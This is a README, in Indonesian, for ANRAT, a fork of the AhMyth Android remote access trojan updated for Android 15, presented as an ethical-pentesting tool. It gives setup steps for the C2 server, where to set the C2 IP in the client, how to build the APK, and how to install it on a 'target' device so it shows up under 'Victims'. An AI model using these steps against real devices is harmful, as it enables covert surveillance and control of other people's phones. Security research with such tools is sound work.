# ANRAT — Android Remote Administration Tool

> ⚠️ **DISCLAIMER:** Proyek ini dibuat **semata-mata untuk keperluan edukasi dan ethical penetration testing**. Penggunaan tool ini terhadap perangkat tanpa izin eksplisit dari pemiliknya adalah **ilegal** dan melanggar hukum. Penulis tidak bertanggung jawab atas penyalahgunaan tool ini.

---

## 📋 Deskripsi

ANRAT adalah modifikasi dari [AhMyth Android RAT](https://github.com/AhMyth/AhMyth-Android-RAT) yang telah di-upgrade agar kompatibel dengan **Android 15 (API 35)**. Proyek ini digunakan untuk simulasi serangan dalam konteks **ethical pentesting** dan **security research**.

### ✅ Perubahan dari Versi Original
- Migrasi penuh dari `android.support.*` ke **AndroidX**
- `compileSdkVersion` & `targetSdkVersion` ditingkatkan ke **35 (Android 15)**
- Kompatibilitas **Foreground Service** untuk Android 14+
- Penanganan `POST_NOTIFICATIONS` runtime permission (Android 13+)
- Gradle ditingkatkan ke **8.6** + AGP **8.3.2** (kompatibel JVM 21)

---

## 🏗️ Struktur Proyek

```
ANRAT/
├── ANRAT-Server/      # C2 Server (Node.js + Electron GUI)
└── ANRAT-client/      # Android Client (APK Source Code)
```

---

## 🛠️ Persyaratan Sistem

### Server (C2)
| Komponen | Versi Minimum |
|---|---|
| Node.js | v14+ |
| npm | v6+ |
| OS | Windows / Linux / macOS |

### Android Client
| Komponen | Versi |
|---|---|
| Android Studio | 2024.x / Panda 3+ |
| JDK | 21 |
| Android SDK | API 35 |
| Target Device | Android 7.0+ (API 24+) |

---

## 🚀 Cara Instalasi & Penggunaan

### 1. Clone Repository
```bash
git clone https://github.com/ilhambachtiarr/ANRAT-NewVersion.git
cd ANRAT-NewVersion
```

### 2. Jalankan C2 Server
```bash
cd ANRAT-Server
npm install
npm start
```
Server GUI akan terbuka. Catat **IP** dan **Port** (default: `42474`) yang digunakan.

### 3. Build Android Client (APK)
1. Buka folder `ANRAT-client/` menggunakan **Android Studio**.
2. Edit file `app/src/main/java/ahmyth/mine/king/ahmyth/IOSocket.java`, ganti IP server:
   ```java
   // Untuk emulator lokal:
   ioSocket = IO.socket("http://10.0.2.2:42474?...");

   // Untuk perangkat fisik (ganti dengan IP lokal Anda):
   ioSocket = IO.socket("http://192.168.1.X:42474?...");
   ```
3. Klik **Build → Generate App Bundles or APKs → Generate APKs**.
4. APK tersedia di: `app/build/outputs/apk/debug/app-debug.apk`

### 4. Install APK ke Perangkat Target (Lab/Emulator)
- **Emulator:** Drag & drop file APK ke layar emulator Android Studio.
- **Perangkat Fisik:** Transfer via ADB:
  ```bash
  adb install app-debug.apk
  ```

### 5. Verifikasi Koneksi
Buka aplikasi di perangkat target → perangkat akan muncul di panel **"Victims"** pada GUI server.

---

## 🔧 Troubleshooting

| Error | Solusi |
|---|---|
| `INSTALL_FAILED_DEPRECATED_SDK_VERSION` | Gunakan APK hasil build dari Android Studio, bukan dari GUI AhMyth |
| `Incompatible Gradle JVM version` | Klik *"Apply compatible Gradle JDK"* di panel Build |
| Perangkat tidak muncul di server | Pastikan IP dan port di `IOSocket.java` sudah benar |
| App crash saat dibuka | Pastikan izin `POST_NOTIFICATIONS` diberikan saat pertama kali dibuka |

---

## 📜 Lisensi

Proyek ini mengikuti lisensi **GPL-3.0** dari AhMyth original. Digunakan hanya untuk keperluan **ethical security research & penetration testing** dengan izin tertulis dari pemilik perangkat target.

---

## 🙏 Kredit

- Original project: [AhMyth Android RAT](https://github.com/AhMyth/AhMyth-Android-RAT) oleh AhMyth
- Android 15 compatibility upgrade: Modifikasi untuk keperluan ethical pentesting
